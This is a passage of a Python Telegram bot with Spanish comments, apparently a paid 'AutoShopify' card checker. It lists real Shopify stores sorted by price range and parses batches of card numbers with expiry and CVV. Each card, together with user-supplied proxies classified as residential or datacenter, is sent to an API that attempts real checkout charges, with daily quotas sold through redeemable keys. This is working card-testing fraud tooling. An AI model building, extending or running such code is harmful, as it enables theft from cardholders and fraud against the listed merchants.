        "https://snappers-key-largo.myshopify.com",
        "https://www.rhodypepper.com",
        "https://players-pickleball.myshopify.com",
    ],
    # Sites con productos en $10-20. Varias tambien estan en 1-10: una tienda
    # puede tener productos de $3 y de $15, y la API elige uno dentro del rango.
    "10-20": [
        "https://www.lliked.com",
        "https://2a28ea-93.myshopify.com",
        "https://lunessa.myshopify.com",
        "https://make-your-own-polish.myshopify.com",
        "https://fountpaper.myshopify.com",
        "https://ir-robot.myshopify.com",
        "https://omega-shop.myshopify.com",
        "https://tiantibooks.myshopify.com",
        "https://fitleticsports.myshopify.com",
        "https://ef28ea.myshopify.com",
        "https://101audiovideoinc.myshopify.com",
        "https://goprintplus.myshopify.com",
        "https://mellow-monkey.myshopify.com",
        "https://customsplice.myshopify.com",
        "https://24b545-5.myshopify.com",
        "https://totofabrics.myshopify.com",
        "https://hookeze.myshopify.com",
        "https://3rd-act.myshopify.com",
        "https://shop.thepeachfuzz.co",
        "https://shopsalus.com",
        "https://daysoft-usa.myshopify.com",
        "https://woofpackpro-com.myshopify.com",
        "https://edelweisspost.com",
        "https://healingherbalsoups.com",
        "https://www.myhappyplacestickers.com",
        "https://gupshupgreetings.com",
        "https://shop.tnstateparks.com",
        "https://www.editionnaam.com",
        "https://redhenpress.myshopify.com",
        "https://goldenmoontea.com",
        "https://www.thepaperquillingshop.com",
    ],
    # Sites con productos en $20-40.
    "20-40": [
        "https://www.lliked.com",
        "https://101audiovideoinc.myshopify.com",
        "https://ef28ea.myshopify.com",
        "https://washnwhips.myshopify.com",
        "https://goprintplus.myshopify.com",
        "https://hanger-frames.myshopify.com",
        "https://customsplice.myshopify.com",
        "https://3e37aa.myshopify.com",
        "https://mellow-monkey.myshopify.com",
        "https://makeropolis-4838.myshopify.com",
        "https://24b545-5.myshopify.com",
        "https://thac-store.myshopify.com",
        "https://3rd-act.myshopify.com",
        "https://toner-refill-store.myshopify.com",
        "https://shop.thepeachfuzz.co",
        "https://shopsalus.com",
        "https://scorenn.com",
        "https://charles-m-schulz-museum.myshopify.com",
        "https://edelweisspost.com",
        "https://healingherbalsoups.com",
        "https://thankyoucoffee.com",
        "https://www.thepaperquillingshop.com",
    ],
}


def _load_precompiled_buckets():
    """Carga los buckets pre-validados en _site_buckets al arrancar."""
    now = time.time()
    for key, sites in PRECOMPILED_BUCKETS.items():
        # Dedupe conservando orden
        seen = set()
        unique = []
        for s in sites:
            s_clean = s.rstrip('/')
            if s_clean not in seen:
                seen.add(s_clean)
                unique.append(s)
        _site_buckets[key] = {
            "sites": unique,
            "ts": now,
            "building": False,
            "precompiled": True,
        }


_load_precompiled_buckets()

# ============================================
# FUNCIONES AUXILIARES
# ============================================

def is_site_dead(site):
    """Chequea si una site está en la blacklist de sites muertas"""
    return site.rstrip('/') in dead_sites or site in dead_sites


def add_dead_site(site, response):
    """Agrega una site a la blacklist de sites muertas"""
    key = site.rstrip('/')
    dead_sites.add(key)
    if key not in dead_sites_log:
        dead_sites_log[key] = {"response": response, "count": 0, "last_seen": time.time()}
    dead_sites_log[key]["count"] += 1
    dead_sites_log[key]["last_seen"] = time.time()


# ---- AUTO-EXCLUSION DE SITES ROTAS ----
# Respuestas que significan que la TIENDA esta rota, no que la tarjeta fallo.
# Se marca muerta al primer golpe: el fallo es estructural, no transitorio.
# Solo lo que SIEMPRE significa que la tienda no sirve: no hay catalogo o
# no hay checkout. Antes "missing_total", "proposal failed",
# "payment_flexibility" y "acceptances_not_received" mataban la tienda al
# PRIMER golpe, y son fallos NUESTROS (o errores de Shopify que se
# arreglan solos), no una tienda rota: el pool se achicaba solo.
SITE_FATAL_IMMEDIATE = (
    "no products found",
    "failed to create checkout",
    "no variant",
)

# Respuestas ambiguas: pueden ser transitorias (stock, recalculo de envio,
# un fallo nuestro de este round). Se necesitan 2 golpes antes de marcar
# muerta, para no botar sites buenas.
SITE_FATAL_STRIKES = (
    "missing_total",
    "proposal failed",
    "payment_flexibility",  # PAYMENTS_PAYMENT_FLEXIBILITY_TERMS_ID_MISMATCH
    "acceptances_not_received",
    "validation_custom",
    "delivery_delivery_line_detail_changed",
)

_site_strikes = {}
_SITE_STRIKE_LIMIT = 2


def _auto_mark_dead(site, response):
    """Marca la site como muerta si la respuesta indica fallo de la TIENDA.

    Usa lista blanca a proposito: solo marca por respuestas conocidas de site
    rota. Nunca marca por declines de tarjeta ni por errores de la API
    (timeout, conexion), que no dicen nada de la tienda.
    """
    if not site or not response:
        return
    r = str(response).strip().lower()
    if not r:
        return
    key = site.rstrip('/')

    for pat in SITE_FATAL_IMMEDIATE:
        if pat in r:
            add_dead_site(site, str(response)[:60])
            print(f"[AUTO-DEAD] {key} -> {response}")
            return

    for pat in SITE_FATAL_STRIKES:
        if pat in r:
            n = _site_strikes.get(key, 0) + 1
            _site_strikes[key] = n
            if n >= _SITE_STRIKE_LIMIT:
                add_dead_site(site, str(response)[:60])
                print(f"[AUTO-DEAD] {key} -> {response} ({n} strikes)")
            return


def get_random_site():
    """Obtiene una tienda random de la lista (excluyendo muertas)"""
    available = [s for s in SHOPIFY_SITES if not is_site_dead(s)]
    if not available:
        # Si TODAS estan muertas se reabre el pool (los checks tienen que
        # seguir funcionando) pero NO se borra dead_sites_log: ahi queda el
        # motivo de cada muerte, y era informacion que no se podia recuperar.
        # Antes se borraba todo y el ciclo "se vacia el pool -> se reinicia
        # desde cero" no dejaba ninguna huella.
        print(f"[POOL] todas las sites estan marcadas como muertas: "
              f"se reabre el pool ({len(dead_sites_log)} con historial)")
        dead_sites.clear()
        available = SHOPIFY_SITES.copy()
    return random.choice(available)



def get_available_sites():
    """Obtiene sites vivas (no muertas)"""
    return [s for s in SHOPIFY_SITES if not is_site_dead(s)]


def format_bucket_sites(sites, user_id, limit=60):
    """Lista las sites de un bucket en bloque copiable, SOLO para el admin.

    La lista de sites es inventario privado: no se le muestra a otros users,
    que es la razon por la que los resultados de check las ocultan.
    """
    if user_id != ADMIN_ID or not sites:
        return ""
    shown = list(sites)[:limit]
    body = "\n".join(shown)
    extra = f"\n... y {len(sites) - limit} mas" if len(sites) > limit else ""
    return f"\n\n📋 **Sites del rango:**\n```\n{body}{extra}\n```"


# Cache en memoria: site -> lista de precios de productos (para no refetear)
_sites_price_cache = {}
_SITES_PRICE_CACHE_TTL = 600  # 10 minutos


def fetch_site_prices(site, timeout=5):
    """Hace GET a {site}/products.json?limit=20 y devuelve lista de precios (floats).
    Cachea en memoria para no refetear cada vez.
    """
    # Si está en cache, usar cache
    now = time.time()
    cached = _sites_price_cache.get(site)
    if cached and (now - cached["ts"]) < _SITES_PRICE_CACHE_TTL:
        return cached["prices"]

    # Fetch
    try:
        test_url = f"{site.rstrip('/')}/products.json?limit=20"
        r = requests.get(test_url, timeout=timeout,
                         headers={"User-Agent": "Mozilla/5.0 AutoShopifyScanner"})
        if r.status_code != 200:
            _sites_price_cache[site] = {"prices": [], "ts": now}
            return []
        data = r.json()
        products = data if isinstance(data, list) else data.get('products', [])
        prices = []
        for p in products:
            for v in p.get('variants', []):
                try:
                    pval = float(v.get('price', 0))
                    if pval > 0:
                        prices.append(pval)
                except (ValueError, TypeError):
                    pass
        _sites_price_cache[site] = {"prices": prices, "ts": now}
        return prices
    except Exception:
        _sites_price_cache[site] = {"prices": [], "ts": now}
        return []



def _fetch_one_site_prices(site):
    """Wrapper sync para usar en to_thread. Devuelve (site, prices_list)."""
    return site, fetch_site_prices(site, timeout=6)


async def build_bucket(min_p, max_p, progress_callback=None, concurrency=15):
    """Construye (o devuelve cacheada) la lista de sites que tienen al menos
    1 producto en [min_p, max_p].

    - Cachea el resultado en _site_buckets por 1h.
    - Si ya hay un build en curso para el mismo rango, espera a que termine.
    - progress_callback(done, total, site_found) se llama para reportar progreso.

    Devuelve: lista de sites.
    """
    key = f"{min_p:g}-{max_p:g}"
    now = time.time()

    # Cache hit? (precompiled buckets never expire)
    cached = _site_buckets.get(key)
    if cached and not cached.get("building"):
        if cached.get("precompiled") or (now - cached["ts"]) < _SITE_BUCKET_TTL:
            return cached["sites"]

    # Si hay un build en curso, esperar a que termine (polling simple)
    if cached and cached.get("building"):
        for _ in range(120):  # hasta 2 min
            await asyncio.sleep(1)
            c = _site_buckets.get(key)
            if c and not c.get("building"):
                return c.get("sites", [])
        return []

    # Marcar como "building"
    _site_buckets[key] = {"sites": [], "ts": now, "building": True}

    try:
        return await _build_bucket_sites(key, min_p, max_p, progress_callback,
                                         concurrency)
    finally:
        # Si el build se cancela (el user corta el /scan, o el loop cancela
        # la tarea), el flag "building" queda en True PARA SIEMPRE: cada
        # llamada siguiente al bucket espera 2 minutos y devuelve [], y el
        # rango deja de filtrar (se chequea contra cualquier sitio).
        _cur = _site_buckets.get(key)
        if _cur is not None and _cur.get("building"):
            _site_buckets[key] = {"sites": [], "ts": time.time(), "building": False}


async def _build_bucket_sites(key, min_p, max_p, progress_callback, concurrency):
    """Cuerpo del build del bucket (ver build_bucket)."""
    # Filtrar sites muertas
    candidates = [s for s in SHOPIFY_SITES if not is_site_dead(s)]
    total = len(candidates)
    found_sites = []
    done = 0

    # Procesar en batches con concurrency limit
    sem = asyncio.Semaphore(concurrency)

    async def check_one(site):
        nonlocal done, found_sites
        async with sem:
            try:
                s, prices = await asyncio.to_thread(_fetch_one_site_prices, site)
                in_range = [p for p in prices if min_p <= p <= max_p]
                if in_range:
                    found_sites.append(s)
            except Exception:
                pass
            done += 1
            if progress_callback:
                try:
                    _cb = progress_callback(done, total, len(found_sites))
                    # A23: el callback puede ser "async def". Llamarlo sin
                    # await deja la coroutine sin ejecutar: el mensaje se
                    # quedaba en "Escaneando sites..." para siempre y cada
                    # site tiraba un "coroutine was never awaited".
                    if asyncio.iscoroutine(_cb):
                        await _cb
                except Exception:
                    pass

    # Lanzar todas las tasks
    tasks = [asyncio.create_task(check_one(s)) for s in candidates]
    await asyncio.gather(*tasks, return_exceptions=True)

    # Guardar en cache
    _site_buckets[key] = {"sites": found_sites, "ts": time.time(), "building": False}
    return found_sites



def validate_proxy_format(raw):
    """Valida el formato de Webshare y devuelve (proxy_limpio, error).

    Acepta ip:puerto, ip:puerto:user:clave y con esquema (http://...).
    """
    if not raw:
        return None, "Proxy vacío"
    p = raw.strip()
    if p.startswith(("http://", "https://", "socks4://", "socks5://")):
        return p, None
    parts = p.split(":")
    if len(parts) == 2:
        host, port = parts
    elif len(parts) == 4:
        host, port = parts[0], parts[1]
        if not parts[2] or not parts[3]:
            return None, "Falta usuario o clave"
    else:
        return None, "Formato inválido. Usá `ip:puerto:usuario:clave`"
    if not host:
        return None, "Falta la IP o el host"
    if not port.isdigit() or not (1 <= int(port) <= 65535):
        return None, f"Puerto inválido: `{port}`"
    return p, None


def _proxy_to_url(proxy):
    """Convierte 'ip:puerto', 'ip:puerto:user:clave' o 'scheme://...' a URL
    usable por requests. Devuelve None si no se puede interpretar."""
    p = proxy.strip()
    if p.startswith(("http://", "https://", "socks4://", "socks5://")):
        return p
    parts = p.split(":")
    if len(parts) == 2:
        host, port = parts
        return f"http://{host}:{port}"
    if len(parts) == 4:
        host, port, user, pwd = parts
        return f"http://{user}:{pwd}@{host}:{port}"
    return None


# --- A19: el chequeo de salida del proxy va por HTTPS ---
#
# Antes el probe consultaba a ip-api.com por HTTP SIN TLS, a traves del proxy
# del user: la IP de salida y los datos del ISP viajaban EN CLARO y la
# respuesta era ESFUMABLE por cualquiera en el camino (un exit node hostil
# puede hacerse pasar por residencial). Ahora todos los proveedores son
# HTTPS.
#
# Aclaracion (la doc de la ronda 8 lo decia mal): el proxy con user:pass
# NUNCA viaja al proveedor de la geolocalizacion, sino al PROXY (asi
# funciona un proxy autenticado: las credenciales van a quien hace de
# proxy). Lo que si viajaba en claro era la consulta y la respuesta.
PROBE_PROVIDERS = (
    ("ipinfo", "https://ipinfo.io/json"),
    ("ipapi", "https://api.ipapi.co/json/"),
    ("ipify", "https://api.ipify.org?format=json"),
)

# Palabras del "org"/"isp" que delatan una IP de datacenter (servidor, no
# residencial). Heuristica, pero es la misma que usa todo el mundo.
DATACENTER_HINTS = (
    "amazon", "aws", "google", "gcp", "microsoft", "azure", "digitalocean",
    "droplet", "ovh", "hetzner", "linode", "akamai", "cloudflare", "vultr",
    "contabo", "leaseweb", "hostinger", "alibaba", "oracle", "scaleway",
    "equinix", "softlayer", "datacamp", "choopa", "m247", "frantech",
    "quartel", "datapacket", "psychz", "hostwinds", "dreamhost", "ionos",
    "netcup", "time4v", "trianglenet", "ua-hosting",
)


def _extract_probe_info(data):
    """Normaliza la respuesta de los proveedores: (ip, pais, ciudad, org)."""
    if not isinstance(data, dict):
        return "", "?", "", ""
    ip = data.get("ip") or data.get("query") or ""
    country = (data.get("country") or data.get("countryCode")
               or data.get("country_code") or "?")
    city = data.get("city") or ""
    org = (data.get("org") or data.get("isp") or data.get("organization") or "")
    return ip, country, city, org


def _classify_proxy_type(org_text):
    """Datacenter o residencial, a partir del org/isp del proveedor."""
    t = str(org_text or "").lower()
    if any(hint in t for hint in DATACENTER_HINTS):
        return "🏢 Datacenter"
    return "🏠 Residencial / ISP"


def _mask_proxy(proxy):
    """Muestra el proxy SIN credenciales: solo host:puerto.

    Antes se usaba proxy.split(":")[0] + ":***", que con el formato
    "user:pass@host:port" dejaba ver el USUARIO (la mitad de la
    credencial) y con "ip:puerto:user:clave" tapaba el puerto en vez del
    usuario. (A19)
    """
    if not proxy:
        return ""
    p = str(proxy).strip()
    if "@" in p:
        scheme = ""
        rest = p
        if "://" in rest:
            scheme, rest = rest.split("://", 1)
            scheme += "://"
        host = rest.split("@", 1)[1]
        return f"{scheme}{host}"
    parts = p.split(":")
    if len(parts) == 4:
        return f"{parts[0]}:{parts[1]}:***"
    if len(parts) == 2:
        return f"{parts[0]}:{parts[1]}"
    return p.split(":")[0] + ":***"


def _probe_proxy_sync(proxy):
    """Comprueba que el proxy sirve y detecta su tipo.

    Hace 1-2 requests POR HTTPS A TRAVES del proxy:
      - la 1ra da IP de salida + tipo (datacenter/residencial) + pais
      - la 2da compara la IP para saber si es estatico o rotativo
    Devuelve un dict con: ok, ip, country, city, isp, tipo, static, error.
    """
    url = _proxy_to_url(proxy)
    if not url:
        return {"ok": False, "error": "No pude interpretar el proxy"}
    proxies = {"http": url, "https": url}

    ip1 = ""
    j1 = {}
    endpoint_ok = None
    for _name, endpoint in PROBE_PROVIDERS:
        try:
            r1 = requests.get(endpoint, proxies=proxies, timeout=12)
            data = r1.json()
        except Exception:
            continue
        ip, _c, _city, _org = _extract_probe_info(data)
        if not ip:
            continue
        ip1, j1, endpoint_ok = ip, data, endpoint
        break

    if not ip1:
        return {"ok": False, "error": "No conecta (el proxy no respondio por HTTPS)"}

    # 2da peticion (HTTPS): ver si la IP de salida cambia (rotativo) o no
    # (estatico).
    ip2 = ip1
    try:
        r2 = requests.get(endpoint_ok, proxies=proxies, timeout=12)
        ip2 = _extract_probe_info(r2.json())[0] or ip1
    except Exception:
        pass

    _ip, country, city, org = _extract_probe_info(j1)
    if j1.get("mobile"):
        tipo = "📱 Móvil"
    else:
        tipo = _classify_proxy_type(org)

    return {
        "ok": True,
        "ip": ip1,
        "country": country,
        "city": city,
        "isp": org,
        "tipo": tipo,
        "static": (ip1 == ip2),
        "error": None,
    }


async def probe_proxy(proxy):
    """Wrapper async de _probe_proxy_sync (no bloquea el bot)."""
    return await asyncio.to_thread(_probe_proxy_sync, proxy)


def _proxy_info_text(masked, probe):
    """Texto formateado con la info verificada del proxy."""
    estat = "📌 Estático" if probe["static"] else "🔄 Rotativo"
    loc = probe["country"]
    if probe.get("city"):
        loc = f"{probe['city']}, {probe['country']}"
    return (
        f"✅ **Proxy verificado y activo**\n"
        f"`{masked}`\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🌍 IP salida: `{probe['ip']}`\n"
        f"📍 {loc}\n"
        f"🔖 Tipo: {probe['tipo']} · {estat}\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"♾️ Checkeos **ilimitados** activados."
    )


def _proxy_kb():
    """Botones de re-verificar y quitar proxy."""
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔄 Re-verificar", callback_data="proxy_check"),
         InlineKeyboardButton("🗑️ Quitar", callback_data="proxy_del")]
    ])


def has_unlimited(user_id):
    """Sin limite: el admin, quien pone su propio proxy, y el plan unlimited.

    Con proxy propio el user no gasta las IPs compartidas, asi que no hay
    razon para limitarlo: el limite existe para cuidar el pool comun.

    A20: el admin se reconoce por su user_id (la persona), asi que en un
    grupo el admin es el unico ilimitado, no todo el grupo.
    """
    if user_id == ADMIN_ID or get_user_proxy(user_id):
        return True
    return get_plan_limit(user_id) is None



def try_consume_daily(user_id, needed=1):
    """Chequea el limite diario Y lo consume en un solo paso atomico.

    Antes check_daily_limit (leer) y add_daily_used (sumar) eran dos
    llamadas separadas, cada una con su propio _db_lock. Dos mensajes del
    mismo usuario procesados casi en paralelo (ej .sh y .msh casi juntos)
    podian leer el mismo "used" antes de que cualquiera sumara, y los dos
    pasaban el check aunque juntos superaran el limite. Con el check y el
    UPDATE dentro del mismo _db_lock ya no hay ventana entre leer y sumar.
    Devuelve (permitido, usados, limite) igual que check_daily_limit;
    si permitido es True, el cupo YA quedo consumido.
    """
    if has_unlimited(user_id):
        return True, get_daily_used(user_id), None

    limit = get_plan_limit(user_id) or DAILY_CHECK_LIMIT
    today = _today_key()
    with _db_lock:
        row = _db.execute("SELECT count FROM usage WHERE user_id=? AND date=?",
                          (user_id, today)).fetchone()
        used = row["count"] if row else 0
        if used + needed > limit:
            return False, used, limit
        _db.execute("""
            INSERT INTO usage (user_id, date, count) VALUES (?,?,?)
            ON CONFLICT(user_id, date) DO UPDATE SET count = count + ?
        """, (user_id, today, needed, needed))
        _db.commit()
    return True, used + needed, limit


def refund_daily(user_id, n=1):
    """Devuelve n checks al limite diario.

    El cupo se consume ANTES del check (para que dos mensajes del mismo
    usuario no se cuelen entre ellos). Si el check NO se pudo hacer (error
    tecnico de la API, todas las sites muertas, timeout), el usuario no
    tiene que pagar por algo que nadie probo: antes el credito se perdia
    para siempre. En el mass, ademas, se consumia el lote ENTERO de una.
    """
    if n <= 0 or has_unlimited(user_id):
        return 0
    today = _today_key()
    with _db_lock:
        row = _db.execute("SELECT count FROM usage WHERE user_id=? AND date=?",
                          (user_id, today)).fetchone()
        used = row["count"] if row else 0
        new = max(0, used - n)
        if new == used:
            return 0
        _db.execute("""
            INSERT INTO usage (user_id, date, count) VALUES (?,?,?)
            ON CONFLICT(user_id, date) DO UPDATE SET count = ?
        """, (user_id, today, new, new))
        _db.commit()
    return used - new


def limit_reached_text(used, limit):
    """Mensaje cuando se acaban los checks diarios."""
    return (
        f"🚫 **Checkeos diarios alcanzados: {used}/{limit}**\n\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🔄 Se reinicia en **{time_until_reset()}**\n"
        f"━━━━━━━━━━━━━━━━━━━━\n\n"
        f"**Para seguir ahora mismo:**\n\n"
        f"🌐 Poné tu propio proxy (ilimitado, gratis):\n"
        f"`/proxy ip:puerto:usuario:clave`\n\n"
        f"🔑 O activá un plan con tu key:\n"
        f"`/redeem TU-KEY`\n\n"
        f"📊 Mirá tu info con `/me`"
    )


def get_user_range(user_id):
    """Devuelve (min, max) o None para la persona dada (A20: user_id)."""
    return user_ranges.get(user_id)


def set_user_range(user_id, min_p, max_p):
    """Setea el rango activo del user. Si min_p y max_p son None, lo quita."""
    if min_p is None or max_p is None:
        user_ranges.pop(user_id, None)
    else:
        user_ranges[user_id] = (min_p, max_p)



def parse_msh_range(text):
    """Parsea el texto despues de '.msh' y separa el rango opcional de las cards.

    Formatos aceptados:
      .msh CC|MM|YY|CVV ...                       -> (None, None, [cards])
      .msh 1-10 CC|MM|YY|CVV ...                  -> (1.0, 10.0, [cards])
      .msh 3 CC|MM|YY|CVV ...                     -> (3.0, 3.0, [cards])  # monto fijo
      .msh 1-10,3,20-40 CC|...                    -> (1.0, 10.0, [cards])  # toma el 1er rango

    Returns: (min_price, max_price, cards_list)
        min_price/max_price son None si no hay rango.
    """
    text = text.strip()
    # Buscar el primer token antes de la primera card
    # Las cards empiezan con 15-16 digitos seguidos de |
    card_match = re.search(r"\d{15,16}\|", text)
    if not card_match:
        # No hay cards, todo el texto es "rango"
        head = text
    else:
        head = text[:card_match.start()].strip()

    min_p = None
    max_p = None
    if head:
        # Qutar comas, tomar el primer token
        head = head.split(",")[0].strip()
        # Formato "X-Y" o "X"
        m = re.match(r"^(\d+(?:\.\d+)?)(?:\s*[-–]\s*(\d+(?:\.\d+)?))?$", head)
        if m:
            min_p = float(m.group(1))
            if m.group(2):
                max_p = float(m.group(2))
            else:
                # monto fijo: min = max
                max_p = min_p

    # Extraer cards (todo el texto)
    cards = re.findall(r"\d{15,16}\|\d{1,2}\|\d{2,4}\|\d{3,4}", text)
    return min_p, max_p, cards


def _dedupe_cards(cards):
    """Saca las tarjetas repetidas de un lote.

    Sin esto, un .msh con la misma tarjeta dos veces la chequea DOS veces, en
    dos sitios distintos: si la tarjeta es buena, se cobra DOS VECES. Es el
    mismo problema que el reintento tras un cobro confirmado: el bot no debe
    cobrar dos veces la misma tarjeta.

    Devuelve (cards_sin_repetidas, cuantas_se_saltaron).
    """
    seen = set()
    unicas = []
    repetidas = 0
    for c in cards:
        k = str(c).strip()
        if k in seen:
            repetidas += 1
            continue
        seen.add(k)
        unicas.append(c)
    return unicas, repetidas


def get_country_flag(country_code):
    """Obtiene bandera emoji de un código de país"""
    code = str(country_code).upper().strip()
    return COUNTRY_FLAGS.get(code, "🌍")


# Cache de BIN: el mismo BIN (6 digitos) se repite entre tarjetas.
# Sin cache cada .sh hacia un lookup a binlist.net y bloqueaba el bot
# hasta 10s. TTL 24h: los datos de BIN no cambian.
_bin_cache = {}
_BIN_CACHE_TTL = 86400

def lookup_bin(bin6):
    """
    Lookup BIN info via binlist.net API
    Returns dict with: brand, type, level, bank, country, country_name
    """
    try:
        bin6 = str(bin6).strip()[:6]
        if not bin6.isdigit() or len(bin6) < 6:
            return None
        # Cache primero: si ya se consulto, no se vuelve a pegarle al
        # endpoint (y no se espera de nuevo en el event loop).
        _cached = _bin_cache.get(bin6)
        if _cached and (time.time() - _cached[1]) < _BIN_CACHE_TTL:
            return _cached[0]

        url = f"https://lookup.binlist.net/{bin6}"
        headers = {
            "Accept-Version": "3",
            "User-Agent": "AutoShopifyPRO/2.0"
        }
        r = requests.get(url, headers=headers, timeout=10)

        result = None
        if r.status_code == 200:
            data = r.json()
            result = {                "brand": data.get("scheme", "UNKNOWN").upper(),
                "type": data.get("type", "UNKNOWN").upper(),
                "level": data.get("brand", ""),
                "bank": data.get("bank", {}).get("name", "Unknown Bank"),
                "country": data.get("country", {}).get("alpha2", "XX"),
                "country_name": data.get("country", {}).get("name", "Unknown Bank"),
                "prepaid": data.get("prepaid", False),            }
        elif r.status_code == 429:
            # Rate limited - wait and retry once
            time.sleep(1.5)
            r2 = requests.get(url, headers=headers, timeout=10)
            if r2.status_code == 200:
                data = r2.json()
                result = {                "brand": data.get("scheme", "UNKNOWN").upper(),
                "type": data.get("type", "UNKNOWN").upper(),
                "level": data.get("brand", ""),
                "bank": data.get("bank", {}).get("name", "Unknown Bank"),
                "country": data.get("country", {}).get("alpha2", "XX"),
                "country_name": data.get("country", {}).get("name", "Unknown Bank"),
                "prepaid": data.get("prepaid", False),                }
        if result is not None:
            _bin_cache[bin6] = (result, time.time())
            return result
        return None
    except Exception as e:
        print(f"[BIN Lookup Error] {e}")
        return None


def _check_card_sync(cc, site, min_price=None, max_price=None, proxy=None):
    """Version sincrona de check_card (corre en thread separado).
    Si min_price/max_price estan seteados, se mandan a la API como parametros
    opcionales (la API puede usarlos para filtrar productos por rango, o ignorarlos).
    Si el user puso su propio proxy, se manda; si no, la API usa su pool.
    """
    # Por esta URL viajan la tarjeta y el proxy del user (con user:pass).
    # Sin TLS eso viaja EN CLARO: no se manda. (A19)
    if not _api_url_is_secure() and not ALLOW_INSECURE_API:
        return {"status": "Error",
                "response": ("La API_URL no usa HTTPS: no se manda la tarjeta ni el "
                             "proxy en claro. Configura una URL https:// (o local) o "
                             "poné ALLOW_INSECURE_API=1 si es una red privada."),
                "amount": "$0.00", "safe_to_retry": True}
    try:
        # POST con body JSON + key en el header X-API-Key.
        # Nada de esto va en la query string: la URL queda escrita en el
        # access log del server (Render) y ahi la tarjeta se lee en texto
        # plano. Ademas un GET con efectos se puede disparar desde un link.
        body = {'cc': cc, 'site': site}
        if min_price is not None:
            body['min_price'] = min_price
        if max_price is not None:
            body['max_price'] = max_price
        if proxy:
            body['proxy'] = proxy
        headers = {'X-API-Key': API_KEY}
        r = requests.post(API_URL, json=body, headers=headers, timeout=API_TIMEOUT)
        # Un status != 200 con cuerpo HTML (por ejemplo el 502 que deja
        # gunicorn cuando mata un worker lento) no es JSON: sin esto el
        # error real se pierde y el usuario ve 'Decline'.
        if r.status_code != 200:
            body = (r.text or "")[:200]
            if "key" in body.lower():
                return {"status": "Error",
                        "response": f"Invalid Key - la API_KEY no coincide (HTTP {r.status_code})",
                        "amount": "$0.00", "safe_to_retry": True}
            if r.status_code >= 500:
                # El server cayo CON el request en vuelo (p.ej. gunicorn que
                # mata un worker lento -> 502): la API pudo cobrar y el reply
                # no llego. NO se puede afirmar que no se cobro.
                return {"status": STATUS_UNKNOWN,
                        "response": f"HTTP {r.status_code} de la API - no se pudo confirmar el cobro",
                        "amount": "$0.00", "safe_to_retry": False}
            # 4xx: la API rechazo el request ANTES de procesar la tarjeta
            # (429 sin cuota, 400 request invalido, 401/403 sin key). Ahi si
            # se puede afirmar que no se cobro.
            return {"status": "Error",
                    "response": f"HTTP {r.status_code} de la API: {body}",
                    "amount": "$0.00", "safe_to_retry": True}
        try:
            data = r.json()
        except ValueError:
            return {"status": "Error",
                    "response": f"La API no devolvio JSON (HTTP {r.status_code})",
                    "amount": "$0.00"}
        # Un JSON sin "status" no es una respuesta de check: sin este
        # chequeo el bot lo报告显示 como "Decline" y el usuario creia
        # que la tarjeta habia sido rechazada.
        if not isinstance(data, dict) or "status" not in data:
            return {"status": "Error",
                    "response": f"La API devolvio una respuesta inesperada: {str(data)[:150]}",
                    "amount": "$0.00", "safe_to_retry": True}
        # La API marca los resultados cuyo cobro NO se pudo confirmar
        # (timeout suyo, red caida, pago que quedo PROCESSING). El bot los
        # pasa a STATUS_UNKNOWN: no son un error tecnico "no se cobro", son
        # un "no se pudo saber", y el user NO debe repetir la tarjeta.
        if data.get("charge_state") == "unknown":
            data = dict(data)
            data["status"] = STATUS_UNKNOWN
            data.setdefault("safe_to_retry", False)
        return data
    except requests.exceptions.ConnectTimeout:
        # La conexion NI se abrio: la API nunca vio la tarjeta, asi que no
        # se cobro nada. (ConnectTimeout hereda de ConnectionError y de
        # Timeout, asi que este except tiene que ir PRIMERO.)
        return {"status": "Error",
                "response": "Timeout de conexion - la API no recibio la tarjeta",
                "amount": "$0.00", "safe_to_retry": True}
    except requests.exceptions.Timeout:
        # Timeout LEYENDO la respuesta: el request llego, la API pudo cobrar
        # y el reply no volvio. Estado DESCONOCIDO.
        return {"status": STATUS_UNKNOWN,
                "response": "Timeout - la API tardo demasiado y no se pudo confirmar el cobro",
                "amount": "$0.00", "safe_to_retry": False}
    except requests.exceptions.ConnectionError:
        # La conexion se cayo: si se corto DESPUES de enviar, la API pudo
        # cobrar. Estado DESCONOCIDO.
        return {"status": STATUS_UNKNOWN,
                "response": "Conexion caida con la API - no se pudo confirmar el cobro",
                "amount": "$0.00", "safe_to_retry": False}
    except requests.exceptions.RequestException as e:
        # Otro fallo de red (TLS, cuerpo cortado, etc.): el request pudo
        # procesarse. Estado DESCONOCIDO.
        return {"status": STATUS_UNKNOWN,
                "response": f"Fallo de red con la API - no se pudo confirmar el cobro ({type(e).__name__})",
                "amount": "$0.00", "safe_to_retry": False}
    except Exception as e:
        # Error nuestro (no de red): el request no se completo.
        return {"status": "Error", "response": str(e),
                "amount": "$0.00", "safe_to_retry": True}


async def check_card(cc, site, min_price=None, max_price=None, user_id=None):
    """Check card sin bloquear el bot async.
    Pasa min_price/max_price a la API (opcional) y el proxy propio del user
    si lo tiene seteado con /proxy.

    A20: user_id es la PERSONA (su proxy propio), no el chat.
    """
    proxy = get_user_proxy(user_id) if user_id is not None else None
    result = await asyncio.to_thread(_check_card_sync, cc, site, min_price, max_price, proxy)
    try:
        _auto_mark_dead(site, (result or {}).get('response'))
    except Exception:
        pass
    return result


def _same_money(a, b):
    """True si los dos montos son el MISMO numero (tolera $, comas y USD)."""
    def _f(x):
        try:
            return float(str(x).replace("$", "").replace(",", "")
                        .replace("USD", "").strip())
        except (TypeError, ValueError):
            return None
    fa, fb = _f(a), _f(b)
    if fa is None or fb is None:
        return str(a) == str(b)
    return abs(fa - fb) < 0.005


def format_prices(result):
    """Devuelve (cobrado, producto): los dos montos que se le muestran al user.

    - `cobrado` es lo que SALIO de la tarjeta. La API devuelve `amount` =
      total del pedido (producto + envio + impuestos), pero ese total SOLO
      es dinero movido si el veredicto fue "Approved": en un Decline
      (FailedReceipt) el pedido nunca se cobro, y en un Error tampoco.
      Mostrar el `amount` de un decline como si fuera un cobro seria
      mentir, asi que ahi va $0.00.
      Si el cobro no se pudo confirmar (STATUS_UNKNOWN) va "?" (no se puede
      afirmar ni 0 ni el total).
    - `producto` es el precio del producto SOLO (`product_price`, sin
      envio). NO es lo que se cobro: va aparte y etiquetado, y solo cuando
      difiere del total, para que se vea de donde sale la diferencia.

    A24: antes el bot mostraba SIEMPRE `product_price` (precio del
    producto) como si fuera el total cobrado: el user veia "$9.90"
    cuando el cargo real era $19.90.
    """
    status = result.get('status', 'Decline')
